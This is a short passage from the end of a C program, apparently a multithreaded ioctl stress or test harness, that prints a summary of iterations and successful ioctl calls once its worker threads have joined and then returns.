	printf("[+] All worker threads joined successfully. Total iterations: %d, successful ioctls: %lu.\n",
	       iter, (unsigned long)atomic_load_explicit(&ok_ioctls, memory_order_relaxed));
	return 0;
}
